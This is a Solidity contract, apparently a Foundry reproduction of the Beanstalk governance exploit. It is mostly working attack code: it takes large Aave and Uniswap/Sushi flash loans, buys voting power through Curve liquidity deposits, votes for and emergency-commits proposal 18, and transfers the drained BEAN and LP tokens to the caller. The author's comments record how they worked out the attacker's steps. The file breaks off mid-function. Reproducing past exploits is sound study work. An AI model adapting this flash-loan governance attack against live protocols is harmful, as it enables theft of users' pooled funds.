// SPDX-License-Identifier: MIT
pragma solidity ^0.8.13;

// import "@openzeppelin/contracts/interfaces/IERC20.sol";
import "@openzeppelin/contracts/token/ERC20/utils/SafeERC20.sol";
import "@uniswap-v2-core/contracts/interfaces/IUniswapV2Pair.sol";
import "@uniswap-v3-periphery/contracts/interfaces/ISwapRouter.sol";
import { Test, console } from "forge-std/Test.sol";


interface IBeanstalk {
    function propose(
        IDiamondCut.FacetCut[] calldata _diamondCut,
        address _init,
        bytes calldata _calldata,
        uint8 _pauseOrUnpause
    ) external;
    // function canPropose() external;
    // function notTooProposed(),

    function vote(uint32 _bip) external;

    function emergencyCommit(uint32 _bip) external;
    function balanceOfRoots(address) external view returns (uint256);
    function totalRoots() external view returns (uint256);
    function depositBeans(uint256 _amount) external;
    function rootsFor(uint32 bipId) external view returns (uint256);
    // function deposit (address account, address token, uint256 season, uint256 amount, uint256 bdv) external; //this was the function the attacker used
    function deposit(address token, uint256 amount) external; //I think this is for an "older" version/implementation
}

interface IDiamondCut {
    enum FacetCutAction { Add, Replace, Remove }

    struct FacetCut {
        address facetAddress;
        FacetCutAction action;
        bytes4[] functionSelectors;
    }
}

interface IAaveLendingPool {
   function flashLoan(
       address receiverAddress,
       address[] calldata assets,
       uint256[] calldata amounts,
       uint256[] calldata modes,
       address onBehalfOf,
       bytes calldata params,
       uint16 referralCode
   ) external;
}

interface IFlashLoanReceiver {
  function executeOperation(
    address[] calldata assets,
    uint256[] calldata amounts,
    uint256[] calldata premiums,
    address initiator,
    bytes calldata params
  ) external returns (bool);
}
 
interface ICurvePool {
   function add_liquidity(uint256[2] memory amounts, uint256 min_mint_amount) external;
   function add_liquidity(uint256[3] memory amounts, uint256 min_mint_amount) external;
   function add_liquidity(uint256[4] memory amounts, uint256 min_mint_amount) external;
 
   function remove_liquidity_imbalance(
       uint256[3] memory amounts,
       uint256 max_burn_amount
   ) external;
 
   function remove_liquidity_one_coin(
       uint256 token_amount,
       int128 i,
       uint256 min_amount
   ) external;
}


interface ICurveLUSDMetaPool {
    function exchange(
        int128 i,               // index of token you’re sending in
        int128 j,               // index of token you want
        uint256 dx,             // amount you're sending in
        uint256 min_dy         // min amount of token j to receive (slippage control)
    ) external;
}

interface IWETH is IERC20 {
    function deposit() external payable;
    function withdraw(uint256) external;
}

contract BeanAttack {
    using SafeERC20 for IERC20;

    address private proposer;
    IBeanstalk private beanStalk;

    IAaveLendingPool aavelendingPool = IAaveLendingPool(0x7d2768dE32b0b80b7a3454c06BdAc94A69DDc7A9);
    IUniswapV2Pair UniswapBEAN3 = IUniswapV2Pair(0x87898263B6C5BABe34b4ec53F22d98430b91e371);
    IUniswapV2Pair SushiSwap = IUniswapV2Pair(0x46E4D8A1322B9448905225E52F914094dBd6dDdF);

    ICurvePool threeCrvPool = ICurvePool(0xbEbc44782C7dB0a1A60Cb6fe97d0b483032FF1C7);
    ICurveLUSDMetaPool LUSD3CRV_fPool = ICurveLUSDMetaPool(0xEd279fDD11cA84bEef15AF5D39BB4d4bEE23F0cA);
    ICurvePool BEAN3CRV_f = ICurvePool(0x3a70DfA7d2262988064A2D051dd47521E43c9BdD);
    ICurvePool BEANLUSD_F = ICurvePool(0xD652c40fBb3f06d6B58Cb9aa9CFF063eE63d465D);

    IERC20 BEAN = IERC20(0xDC59ac4FeFa32293A95889Dc396682858d52e5Db); // BEAN token address
    IERC20 DAI = IERC20(0x6B175474E89094C44Da98b954EedeAC495271d0F);
    IERC20 USDC = IERC20(0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48);
    IERC20 USDT = IERC20(0xdAC17F958D2ee523a2206206994597C13D831ec7);
    IERC20 THREECRV = IERC20(0x6c3F90f043a72FA612cbac8115EE7e52BDe6E490);
    IWETH WETH = IWETH(0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2);

    IERC20 LUSD = IERC20(0x5f98805A4E8be255a32880FDeC7F6728C6568bA0);

    constructor(address _beanStalk) payable {
        require (msg.value == 69);
        proposer = msg.sender;
        beanStalk = IBeanstalk(_beanStalk);
    }

    function vote(uint32 bipId) internal {
        require(msg.sender == proposer, "Only proposer can vote");
        beanStalk.vote(bipId);
    }

    function attack() external {

        address BEAN_addr = 0xDC59ac4FeFa32293A95889Dc396682858d52e5Db;
        address BEAN3CRV_f_addr =0x3a70DfA7d2262988064A2D051dd47521E43c9BdD;
        address BEANLUSD_F_addr =0xD652c40fBb3f06d6B58Cb9aa9CFF063eE63d465D;
        // address LUSD =0x5f98805A4E8be255a32880FDeC7F6728C6568bA0;
        // address USDC = 0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48;
        // address USDT = 0xdAC17F958D2ee523a2206206994597C13D831ec7;
        // address DAI = 0x6B175474E89094C44Da98b954EedeAC495271d0F;
        address uniSwapV2ERC = 0x87898263B6C5BABe34b4ec53F22d98430b91e371;
        // address WETH = 0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2;
        // (bool success, ) = proposer.call{value: 69}("");
        // require(success, "Attack failed");
        // aaveflash();
        // console.log("ATTACK TRIGGERED");
        // console.log("Address(this): %s", address(this));
        // console.log("msg.sender: %s", msg.sender);
        // console.log("ETH balance: %s", address(this).balance);
        // console.log("BEAN balance: %s", IERC20(BEAN).balanceOf(address(this))); //its giving me 61 million idk why the attacker did 36 million maybe didn't want to 100% drain for a red flag? idk
        // console.log("BEAN:3CRV LP balance: %s", IERC20(BEAN3CRV_f).balanceOf(address(this))); //this balances makes sense and are in the same ballpark
        // console.log("BEAN:LUSD LP balance: %s", IERC20(BEANLUSD_F).balanceOf(address(this))); //this balances makes sense and are in the same ballpark
        // console.log("LUSD balance: %s", IERC20(LUSD).balanceOf(address(this)));
        // console.log("USDC balance: %s", IERC20(USDC).balanceOf(address(this)));
        // console.log("USDT balance: %s", IERC20(USDT).balanceOf(address(this)));
        // console.log("DAI balance: %s", IERC20(DAI).balanceOf(address(this)));
        // console.log("UNISWAPV2ERC balance: %s", IERC20(uniSwapV2ERC).balanceOf(address(this)));

        // IERC20(BEAN).safeTransfer(msg.sender, IERC20(BEAN).balanceOf(address(this)));
        // IERC20(BEAN).safeTransfer(msg.sender, 36_000_000 * 1e6); // Transfer 36 million BEAN to the 
        IERC20(BEAN_addr).safeTransfer(msg.sender, IERC20(BEAN_addr).balanceOf(address(this)));
        IERC20(BEAN3CRV_f_addr).safeTransfer(msg.sender, IERC20(BEAN3CRV_f_addr).balanceOf(address(this)));
        IERC20(BEANLUSD_F_addr).safeTransfer(msg.sender, IERC20(BEANLUSD_F_addr).balanceOf(address(this)));
        IERC20(uniSwapV2ERC).safeTransfer(msg.sender, IERC20(uniSwapV2ERC).balanceOf(address(this)));
        // console.log("TEST WETH BALANCE: %s", IERC20(WETH).balanceOf(address(this))); // the attacker could have taken straight WETH but didn't (I think)


        // console.log("before mint balance", IERC20(BEAN).balanceOf(msg.sender));

        //@dev Im actually not sure they minted in this attack they may have only transferred but the bean balance is not the 36Mil on the tx hash so im not entirely sure why its closer to 61 Mil
        // I think they only minted in the Bip18 (contract name: initBip18) for the ukraine dono
        // IBean(BEAN).mint(msg.sender, 36084584376516); //I guess the attacker didn't want to overinflate the minting but idk why this number specifically
        // console.log("after mint balance", IERC20(BEAN).balanceOf(msg.sender));

        // console.log("ATTACK ENDED");

    }

    function run() external {
        aaveflash();
        console.log("attack ended");
    }

    function aaveflash() internal {

       address[] memory assets = new address[](3);
       assets[0] = address(DAI);
       assets[1] = address(USDC);
       assets[2] = address(USDT);

       uint256[] memory amounts = new uint256[](3);
       amounts[0] = 350_000_000 * 1e18; // DAI
       amounts[1] = 500_000_000 * 1e6;  // USDC
       amounts[2] = 150_000_000 * 1e6;  // USDT

       uint256[] memory modes = new uint256[](3); //just leave as 0 for No Debt (flash loan mode)

       aavelendingPool.flashLoan(
           address(this),
           assets,
           amounts,
           modes,
           address(this),
        //    "",
           new bytes(0),
           0
       );
       console.log("AAVE FLASH LOAN EXECUTED");
       handleProfit();
    }

    function executeOperation(
    address[] calldata assets,
    uint256[] calldata amounts,
    uint256[] calldata premiums,
    address, //initiator,
    bytes calldata //params
    ) external returns (bool) {
    console.log("INSIDE executeOperation");
    // Log balances of each borrowed asset
    // for (uint i = 0; i < assets.length; i++) {
    //     uint256 balance = IERC20(assets[i]).balanceOf(address(this));
    //     console.log("Received flash loan for asset %s: %s", assets[i], balance);
    // }

    uint256 amountBEAN = 32_100_951 * 1e6; // 32.1M BEAN
    // uint256 amountBEAN = 69;

    UniswapBEAN3.swap(
        0, // amount0Out
        amountBEAN, // amount1Out
        address(this), // to
        abi.encode("flash") // triggers uniswapV2Call()
    );


    // console.log("LUSD balance before LUSD-> 3CRV deposit: %s", LUSD.balanceOf(address(this)));
    // console.log("THREECRV balance before LUSD-> 3CRV deposit: %s", THREECRV.balanceOf(address(this)));
    // uint256 threecrvBefore = THREECRV.balanceOf(address(this));

    LUSD3CRV_fPool.exchange(
        0, // index of token you’re sending in (3CRV)
        1, // index of token you want (LUSD)
        LUSD.balanceOf(address(this)), // amount you're sending in
        0 // min amount of token j to receive (slippage control)
    );
    // console.log("LUSD balance after LUSD-> 3CRV deposit: %s", LUSD.balanceOf(address(this)));
    // console.log("THREECRV balance after LUSD-> 3CRV deposit: %s", THREECRV.balanceOf(address(this)));
    // console.log("3CRV gained from LUSD->3CRV deposit: %s", THREECRV.balanceOf(address(this)) - threecrvBefore); //matching the ~16 mill

    
    //@dev had to add "via_ir = true" to foundry.toml to get this to work
    //may want to try and streamline this contract later once things are working to fix and make more realistic... we'll see how tired I am by that point
    // IERC20(address(threeCrvPool)).approve(address(threeCrvPool), type(uint256).max);
    // uint256 DAIbefore = DAI.balanceOf(address(this)); //inded 0
    // uint256 USDCbefore = USDC.balanceOf(address(this)); //index 1
    // uint256 USDTbefore = USDT.balanceOf(address(this)); //index 2

    console.log("3Crv balance before withdrawal: %s", THREECRV.balanceOf(address(this)));
    // console.log("3CrvPool balance of USDC before deposit: %s", USDC.balanceOf(address(threeCrvPool)));
    // console.log("3CrvPool balance of USDT before deposit: %s", USDT.balanceOf(address(threeCrvPool)));

    uint256[3] memory totalOwed;
    for (uint i = 0; i < assets.length; i++) {
        totalOwed[i] = amounts[i] + premiums[i];
        // console.log("total owed x 10%s for asset %s: %s", assets[i], (totalOwed[i] * 101) / 100);
    }

    // uint256[3] memory totaltoWithdraw = [
    //     uint256(365_758_059_000_000_000_000_000_000), // 365,758,059 * 1e18 (DAI)
    //     uint256(522_487_380_000_000),                 // 522,487,380 * 1e6 (USDC)
    //     uint256(156_732_232_000_000)                  // 156,732,232 * 1e6 (USDT)
    // ];
    
    
    threeCrvPool.remove_liquidity_imbalance(totalOwed, type(uint256).max); // remove liquidity from 3CRV pool
    //@dev im actually not too sure exactly where they got their numbers from of
    //522,487,380 USDC, 365,758,059 DAI, and 156,732,232 USDT
    //it looks like they over-withdrew from the pool for profit for each token.
    //but how would they withdraw all exactly correct, shouldnt there be a 3CRV left over?
    //or wouldnt it make sense to do a last withdarwal to just withdraw any remaining into a single token like USDC?
    //honestly not sure exactly what those numbers are.. maybe like x1.1 of amounts owed
    //but again I only see the 3 transactions and would expect a 4th final one to withdraw any remaining 3CRV
    // whatever I've been trying to do things exactly but looking at articles and honestly chatGPT anaylsis
    // I can't figure out these exact numbers, or if they may have even left/wasted some 3CRV in the pool (or even risk a revert?)
    // ok its not like just 5% or 1% more than owed... I really have no idea how they defined these numbers
    // YOU KNOW WHATEVER SUE ME I CANT FIGURE IT OUT IM GONNA DO IT MY WAY



    // console.log("DAI gained from 3CRV->DAI deposit: %s", DAI.balanceOf(address(this)) - DAIbefore);
    // console.log("USDC gained from 3CRV->USDC deposit: %s", USDC.balanceOf(address(this)) - USDCbefore);
    // console.log("USDT gained from 3CRV->USDT deposit: %s", USDT.balanceOf(address(this)) - USDTbefore);
    // console.log("3Crvl balance after withdrawal: %s", THREECRV.balanceOf(address(this)));

    // uint256 usdtinter = USDT.balanceOf(address(this));

    //grabbing wahtever is left into USDC... again no idea why the attacer didn't do this
    threeCrvPool.remove_liquidity_one_coin(
        THREECRV.balanceOf(address(this)), // amount of 3CRV to remove
        1, // index of token you want (LUSD)
        0 // min amount of token j to receive (slippage control)
    );

    // uint256 usdtintergained = USDT.balanceOf(address(this)) - usdtinter;
    // console.log("USDT gained from 3CRV->USDT deposit: %s", usdtintergained);
    // console.log("checking 3CRV balance after USDT withdrawal: %s", THREECRV.balanceOf(address(this)));


    

    // Repay loan: approve lending pool to pull amounts + fee
    for (uint i = 0; i < assets.length; i++) {
        // uint256 totalOwed = amounts[i] + premiums[i];
        // console.log("premium for asset %s: %s", assets[i], premiums[i]);
        // console.log("Total owed for asset %s: %s", assets[i], totalOwed);
        // console.log("Current balance for asset %s: %s", assets[i], IERC20(assets[i]).balanceOf(address(this)));
        IERC20(assets[i]).forceApprove(msg.sender, totalOwed[i]); // I actually hate USDT
        console.log("total owed for asset %s: %s", assets[i], totalOwed[i]);
        console.log("Current balance for asset %s: %s", assets[i], IERC20(assets[i]).balanceOf(address(this)));
        console.log(totalOwed[i] <= IERC20(assets[i]).balanceOf(address(this)));
    }

    // console.log("Swapping %s BEAN for 3CRV", amountBEAN);
    // console.log("bean balance before swap: %s", BEAN.balanceOf(address(this)));

    // console.log("bean balance after swap: %s", BEAN.balanceOf(address(this)));

    console.log("END OF EXECUTEOPERATION");
    return true;
    }

    function uniswapV2Call(address sender, uint amount0, uint amount1, bytes calldata data) external {
        if (msg.sender == address(UniswapBEAN3)) {
            handleUniswapBEAN3(sender, amount0, amount1, data);
            // console.log("UniswapV2Call- UNISWAPBEAN3 triggered");
            // // console.log("bean balance: ", BEAN.balanceOf(address(this)));
            // // console.log("amount0: ", amount0);
            // // console.log("amount1: ", amount1);

            // uint256 fee = ((amount1 * 3) / 997) + 1;
            // // console.log("fee: ", fee);
            // uint256 amountOwed = amount1 + fee;

            // uint256 amountLUSD = 11_643_066 * 1e18; // 11.64M LUSD

            // // console.log("sushi token 0:", SushiSwap.token0());
            // // console.log("sushi token 1:", SushiSwap.token1());

            // SushiSwap.swap(
            //     amountLUSD, // amount0Out
            //     0, // amount1Out
            //     address(this), // to
            //     abi.encode("flash") // triggers uniswapV2Call()
            // );


            // // console.log("BEAN balance before repayment", BEAN.balanceOf(address(this)));
            // // console.log("BEAN owed:", amountOwed);
            // console.log(amountOwed < BEAN.balanceOf(address(this)));
            // BEAN.safeTransfer(address(UniswapBEAN3), amountOwed); // send BEAN back to Uniswap
            // // console.log("just check if whatever tokens got sent");
            // // console.log(IERC20(UniswapBEAN3.token0()).balanceOf(address(this)));
            // // console.log(IERC20(UniswapBEAN3.token1()).balanceOf(address(this)));
            // console.log("END OF V2CALL - UNISWAPBEAN3");
        }

        if (msg.sender == address(SushiSwap)) {
            handleSushiSwap(sender, amount0, amount1, data);
            // console.log("UniswapV2Call- UNISWAPSUSHI triggered");
            // // console.log("l t1: ", amount1);
            // uint256 fee = ((amount0 * 31) / 9975) + 1; //ok i though the fee is .25% but anything lower than this reverts.. whatever
            // // console.log("fee: ", fee);
            // uint256 amountOwed = amount0 + fee;

            // uint256[3] memory amounts = [
            //     uint256(350_000_000) * 1e18, // DAI
            //     uint256(500_000_000) * 1e6,  // USDC
            //     uint256(150_000_000) * 1e6   // USDT
            // ];

            // // console.log("DAI balance before threeCRVPool deposit: ", DAI.balanceOf(address(this)));
            // // console.log("USDC balance before threeCRVPool deposit: ", USDC.balanceOf(address(this)));
            // // console.log("USDT balance before threeCRVPool deposit: ", USDT.balanceOf(address(this)));
            // // console.log("THREECRV balance before threeCRVPool deposit: ", THREECRV.balanceOf(address(this)));
            // // console.log("LUSD balance before threeCRVPool deposit: ", LUSD.balanceOf(address(this)));

            // DAI.forceApprove(address(threeCrvPool), type(uint256).max);
            // USDC.forceApprove(address(threeCrvPool), type(uint256).max);
            // USDT.forceApprove(address(threeCrvPool), type(uint256).max);

            // threeCrvPool.add_liquidity(amounts, 0); // add liquidity to 3CRV pool


            // // console.log("THREECRV balance after threeCRVPool deposit: ", THREECRV.balanceOf(address(this)));
            // // console.log("DAI balance after threeCRVPool deposit: ", DAI.balanceOf(address(this)));
            // // console.log("USDC balance after threeCRVPool deposit: ", USDC.balanceOf(address(this)));
            // // console.log("USDT balance after threeCRVPool deposit: ", USDT.balanceOf(address(this)));
            // // console.log("LUSD balance after threeCRVPool deposit: ", LUSD.balanceOf(address(this)));

            // // console.log("LUSD before swap:", LUSD.balanceOf(address(this)));
            // uint256 lusdAmount = LUSD.balanceOf(address(this));
            // // console.log("3CRV before swap:", THREECRV.balanceOf(address(this)));
            // LUSD.forceApprove(address(LUSD3CRV_fPool), type(uint256).max);
            // THREECRV.forceApprove(address(LUSD3CRV_fPool), type(uint256).max);
            // LUSD3CRV_fPool.exchange(
            //     1,
            //     0,
            //     // LUSD.balanceOf(address(this)),
            //     15_000_000*1e18, // min amount of 3CRV to receive (slippage control)
            //     0
            // );
            // // console.log("Lusd after swap:", LUSD.balanceOf(address(this)));
            // // console.log("lusd gained:", LUSD.balanceOf(address(this)) - lusdAmount);
            // // console.log("3CRV after swap:", THREECRV.balanceOf(address(this)));

            // uint256[2] memory bean3crvAmounts;
            // bean3crvAmounts[0] = 0;
            // bean3crvAmounts[1] = THREECRV.balanceOf(address(this));
            // THREECRV.forceApprove(address(BEAN3CRV_f), type(uint256).max);

            // uint256 BEAN3CRVbefore = IERC20(address(BEAN3CRV_f)).balanceOf(address(this));

            // BEAN3CRV_f.add_liquidity(bean3crvAmounts, 0);//this gives governance power

            // uint256 bean3CRVreceived = IERC20(address(BEAN3CRV_f)).balanceOf(address(this)) - BEAN3CRVbefore;
            // // console.log("BEAN3CRV_f balance after deposit: ", IERC20(address(BEAN3CRV_f)).balanceOf(address(this)));

            // BEAN.forceApprove(address(BEANLUSD_F), type(uint256).max);
            // LUSD.forceApprove(address(BEANLUSD_F), type(uint256).max);
            // // console.log("BEAN balance before deposit: ", BEAN.balanceOf(address(this)));
            // // console.log("LUSD balance before deposit: ", LUSD.balanceOf(address(this)));
            // // console.log("BEANLUSD_F balance before deposit: ", IERC20(address(BEANLUSD_F)).balanceOf(address(this)));

            // uint256[2] memory beanLUSDAmounts;
            // beanLUSDAmounts[0] = BEAN.balanceOf(address(this));
            // beanLUSDAmounts[1] = LUSD.balanceOf(address(this));

            // uint256 beanbefore = IERC20(address(BEANLUSD_F)).balanceOf(address(this));

            // BEANLUSD_F.add_liquidity(beanLUSDAmounts, 0);//this gives governance power 795_000_000*1e18
            // uint256 beanLUSDreceived = IERC20(address(BEANLUSD_F)).balanceOf(address(this)) - beanbefore;
            // // console.log("BEANLUSD_F balance after deposit: ", IERC20(address(BEANLUSD_F)).balanceOf(address(this)));
            // // console.log("BEAN balance after deposit: ", BEAN.balanceOf(address(this)));
            // // console.log("BEANthree_F balance after deposit: ", IERC20(address(BEAN3CRV_f)).balanceOf(address(this)));

            // //deposit to protocal
            // // beanStalk.deposit(address(this), address(BEANLUSD_F), 6074, IERC20(address(BEANLUSD_F)).balanceOf(address(this)), 57932975182545); //this is the correct/exact transaction of the attack at the block number
            // IERC20(address(BEAN3CRV_f)).forceApprove(address(beanStalk), type(uint256).max);
            // IERC20(address(BEANLUSD_F)).forceApprove(address(beanStalk), type(uint256).max);
            // beanStalk.deposit(address(BEAN3CRV_f), IERC20(address(BEAN3CRV_f)).balanceOf(address(this)));
            // beanStalk.deposit(address(BEANLUSD_F), IERC20(address(BEANLUSD_F)).balanceOf(address(this)));
            // beanStalk.vote(18);
            // // console.log("balances before commit");
            // // console.log("ETH balance: %s", address(this).balance);
            // // console.log("BEAN balance: %s", BEAN.balanceOf(address(this)));
            // // console.log("BEAN:3CRV LP balance: %s", IERC20(address(BEAN3CRV_f)).balanceOf(address(this)));
            // // console.log("BEAN:LUSD LP balance: %s", IERC20(address(BEANLUSD_F)).balanceOf(address(this)));
            // // console.log("LUSD balance: %s", LUSD.balanceOf(address(this)));
            // // console.log("USDC balance: %s", USDC.balanceOf(address(this)));
            // // console.log("USDT balance: %s", USDT.balanceOf(address(this)));
            // // console.log("DAI balance: %s", DAI.balanceOf(address(this)));
            // // console.log("3CRV balance: %s", THREECRV.balanceOf(address(this)));
            
            // beanStalk.emergencyCommit(18); // Commit to the BIP with ID 18
            // // console.log("EMERGENCY COMMIT DONE");
            // // console.log("balances after commit");
            // // console.log("ETH balance: %s", address(this).balance);
            // // console.log("BEAN balance: %s", BEAN.balanceOf(address(this)));
            // // console.log("BEAN:3CRV LP balance: %s", IERC20(address(BEAN3CRV_f)).balanceOf(address(this)));
            // // console.log("BEAN:LUSD LP balance: %s", IERC20(address(BEANLUSD_F)).balanceOf(address(this)));
            // // console.log("LUSD balance: %s", LUSD.balanceOf(address(this)));
            // // console.log("USDC balance: %s", USDC.balanceOf(address(this)));
            // // console.log("USDT balance: %s", USDT.balanceOf(address(this)));
            // // console.log("DAI balance: %s", DAI.balanceOf(address(this)));
            // // console.log("3CRV balance: %s", THREECRV.balanceOf(address(this)));

            // // BEAN3CRV_f.remove_liquidity_one_coin(bean3CRVreceived, 1, 0); // remove liquidity from BEAN:3CRV pool
            // BEAN3CRV_f.remove_liquidity_one_coin(IERC20(address(BEAN3CRV_f)).balanceOf(address(this)), 1, 0); // remove liquidity from BEAN:3CRV pool
            // // BEAN3CRV_f.remove_liquidity_one_coin(beanLUSDAmounts[1], 1, 1);
            // // BEANLUSD_F.remove_liquidity_one_coin(beanLUSDAmounts[0], 0, 0);
            // // BEANLUSD_F.remove_liquidity_one_coin(beanLUSDreceived, 1, 0);
            // BEANLUSD_F.remove_liquidity_one_coin(IERC20(address(BEANLUSD_F)).balanceOf(address(this)), 1, 0); // remove liquidity from BEAN:LUSD pool


            // console.log("BALABNCES AFTER LIQUIDITY REMOVAL");
            // console.log("ETH balance: %s", address(this).balance);
            // console.log("BEAN balance: %s", BEAN.balanceOf(address(this)));
            // console.log("BEAN:3CRV LP balance: %s", IERC20(address(BEAN3CRV_f)).balanceOf(address(this)));
            // console.log("BEAN:LUSD LP balance: %s", IERC20(address(BEANLUSD_F)).balanceOf(address(this)));
            // console.log("LUSD balance: %s", LUSD.balanceOf(address(this)));
            // console.log("USDC balance: %s", USDC.balanceOf(address(this)));
            // console.log("USDT balance: %s", USDT.balanceOf(address(this)));
            // console.log("DAI balance: %s", DAI.balanceOf(address(this)));
            // console.log("3CRV balance: %s", THREECRV.balanceOf(address(this)));

            

            // // LUSD3CRV_fPool.exchange(
            // //     0,
            // //     1,
            // //     // LUSD.balanceOf(address(this)),
            // //     15_000_000*1e18, // min amount of 3CRV to receive (slippage control)
            // //     0
            // // );


            // console.log("LUSD before repayment", LUSD.balanceOf(address(this)));
            // console.log("LUSD to repay: ", amountOwed);
            // console.log(amountOwed < LUSD.balanceOf(address(this)));
            // LUSD.safeTransfer(address(SushiSwap), amountOwed); // send LUSD back to SushiSwap

            // console.log("END OF V2CALL - SUSHI");
        }
        
    }

    function handleUniswapBEAN3(
        address, //sender
        uint, //amount0
        uint amount1, //amount1
        bytes calldata //data
    ) internal {
        console.log("UniswapV2Call- UNISWAPBEAN3 triggered");
            // console.log("bean balance: ", BEAN.balanceOf(address(this)));
            // console.log("amount0: ", amount0);
            // console.log("amount1: ", amount1);

            uint256 fee = ((amount1 * 3) / 997) + 1;
            // console.log("fee: ", fee);
            uint256 amountOwed = amount1 + fee;

            uint256 amountLUSD = 11_643_066 * 1e18; // 11.64M LUSD

            // console.log("sushi token 0:", SushiSwap.token0());
            // console.log("sushi token 1:", SushiSwap.token1());

            SushiSwap.swap(
                amountLUSD, // amount0Out
                0, // amount1Out
                address(this), // to
                abi.encode("flash") // triggers uniswapV2Call()
            );


            // console.log("BEAN balance before repayment", BEAN.balanceOf(address(this)));
            // console.log("BEAN owed:", amountOwed);
            console.log(amountOwed < BEAN.balanceOf(address(this)));
            BEAN.safeTransfer(address(UniswapBEAN3), amountOwed); // send BEAN back to Uniswap
            // console.log("just check if whatever tokens got sent");
            // console.log(IERC20(UniswapBEAN3.token0()).balanceOf(address(this)));
            // console.log(IERC20(UniswapBEAN3.token1()).balanceOf(address(this)));
            console.log("END OF V2CALL - UNISWAPBEAN3");
    }

    function handleSushiSwap(
        address,
        uint amount0,
        uint,
        bytes calldata
    ) internal {
        console.log("UniswapV2Call- UNISWAPSUSHI triggered");
        // console.log("l t1: ", amount1);
        uint256 fee = ((amount0 * 31) / 9975) + 1; //ok i though the fee is .25% but anything lower than this reverts.. whatever
        // console.log("fee: ", fee);
            uint256 amountOwed = amount0 + fee;

            uint256[3] memory amounts = [
                uint256(350_000_000) * 1e18, // DAI
                uint256(500_000_000) * 1e6,  // USDC
                uint256(150_000_000) * 1e6   // USDT
            ];

            // console.log("DAI balance before threeCRVPool deposit: ", DAI.balanceOf(address(this)));
            // console.log("USDC balance before threeCRVPool deposit: ", USDC.balanceOf(address(this)));
            // console.log("USDT balance before threeCRVPool deposit: ", USDT.balanceOf(address(this)));
            // console.log("THREECRV balance before threeCRVPool deposit: ", THREECRV.balanceOf(address(this)));
            // console.log("LUSD balance before threeCRVPool deposit: ", LUSD.balanceOf(address(this)));

            DAI.forceApprove(address(threeCrvPool), type(uint256).max);
            USDC.forceApprove(address(threeCrvPool), type(uint256).max);
            USDT.forceApprove(address(threeCrvPool), type(uint256).max);

            threeCrvPool.add_liquidity(amounts, 0); // add liquidity to 3CRV pool


            // console.log("THREECRV balance after threeCRVPool deposit: ", THREECRV.balanceOf(address(this)));
            // console.log("DAI balance after threeCRVPool deposit: ", DAI.balanceOf(address(this)));
            // console.log("USDC balance after threeCRVPool deposit: ", USDC.balanceOf(address(this)));
            // console.log("USDT balance after threeCRVPool deposit: ", USDT.balanceOf(address(this)));
            // console.log("LUSD balance after threeCRVPool deposit: ", LUSD.balanceOf(address(this)));

            // console.log("LUSD before swap:", LUSD.balanceOf(address(this)));
            // uint256 lusdAmount = LUSD.balanceOf(address(this));
            // console.log("3CRV before swap:", THREECRV.balanceOf(address(this)));
            LUSD.forceApprove(address(LUSD3CRV_fPool), type(uint256).max);
            THREECRV.forceApprove(address(LUSD3CRV_fPool), type(uint256).max);
            LUSD3CRV_fPool.exchange(
                1,
                0,
                // LUSD.balanceOf(address(this)),
                15_000_000*1e18, // min amount of 3CRV to receive (slippage control)
                0
            );
            // console.log("Lusd after swap:", LUSD.balanceOf(address(this)));
            // console.log("lusd gained:", LUSD.balanceOf(address(this)) - lusdAmount);
            // console.log("3CRV after swap:", THREECRV.balanceOf(address(this)));

            uint256[2] memory bean3crvAmounts;
            bean3crvAmounts[0] = 0;
            bean3crvAmounts[1] = THREECRV.balanceOf(address(this));
            THREECRV.forceApprove(address(BEAN3CRV_f), type(uint256).max);

            // uint256 BEAN3CRVbefore = IERC20(address(BEAN3CRV_f)).balanceOf(address(this));

            BEAN3CRV_f.add_liquidity(bean3crvAmounts, 0);//this gives governance power

            // uint256 bean3CRVreceived = IERC20(address(BEAN3CRV_f)).balanceOf(address(this)) - BEAN3CRVbefore;
            // console.log("BEAN3CRV_f balance after deposit: ", IERC20(address(BEAN3CRV_f)).balanceOf(address(this)));

            BEAN.forceApprove(address(BEANLUSD_F), type(uint256).max);
            LUSD.forceApprove(address(BEANLUSD_F), type(uint256).max);
            // console.log("BEAN balance before deposit: ", BEAN.balanceOf(address(this)));
            // console.log("LUSD balance before deposit: ", LUSD.balanceOf(address(this)));
            // console.log("BEANLUSD_F balance before deposit: ", IERC20(address(BEANLUSD_F)).balanceOf(address(this)));

            uint256[2] memory beanLUSDAmounts;
            beanLUSDAmounts[0] = BEAN.balanceOf(address(this));
            beanLUSDAmounts[1] = LUSD.balanceOf(address(this));

            // uint256 beanbefore = IERC20(address(BEANLUSD_F)).balanceOf(address(this));

            BEANLUSD_F.add_liquidity(beanLUSDAmounts, 0);//this gives governance power 795_000_000*1e18
            // uint256 beanLUSDreceived = IERC20(address(BEANLUSD_F)).balanceOf(address(this)) - beanbefore;
            // console.log("BEANLUSD_F balance after deposit: ", IERC20(address(BEANLUSD_F)).balanceOf(address(this)));
            // console.log("BEAN balance after deposit: ", BEAN.balanceOf(address(this)));
            // console.log("BEANthree_F balance after deposit: ", IERC20(address(BEAN3CRV_f)).balanceOf(address(this)));

            //deposit to protocal
            // beanStalk.deposit(address(this), address(BEANLUSD_F), 6074, IERC20(address(BEANLUSD_F)).balanceOf(address(this)), 57932975182545); //this is the correct/exact transaction of the attack at the block number
            IERC20(address(BEAN3CRV_f)).forceApprove(address(beanStalk), type(uint256).max);
            IERC20(address(BEANLUSD_F)).forceApprove(address(beanStalk), type(uint256).max);
            beanStalk.deposit(address(BEAN3CRV_f), IERC20(address(BEAN3CRV_f)).balanceOf(address(this)));
            beanStalk.deposit(address(BEANLUSD_F), IERC20(address(BEANLUSD_F)).balanceOf(address(this)));
            beanStalk.vote(18);
            // console.log("balances before commit");
            // console.log("ETH balance: %s", address(this).balance);
            // console.log("BEAN balance: %s", BEAN.balanceOf(address(this)));
            // console.log("BEAN:3CRV LP balance: %s", IERC20(address(BEAN3CRV_f)).balanceOf(address(this)));
            // console.log("BEAN:LUSD LP balance: %s", IERC20(address(BEANLUSD_F)).balanceOf(address(this)));
            // console.log("LUSD balance: %s", LUSD.balanceOf(address(this)));
            // console.log("USDC balance: %s", USDC.balanceOf(address(this)));
            // console.log("USDT balance: %s", USDT.balanceOf(address(this)));
            // console.log("DAI balance: %s", DAI.balanceOf(address(this)));
            // console.log("3CRV balance: %s", THREECRV.balanceOf(address(this)));

            console.log("BEFORE COMMIT");
            beanStalk.emergencyCommit(18); // Commit to the BIP with ID 18
            console.log("AFTER COMMIT");
            // console.log("balances after commit");
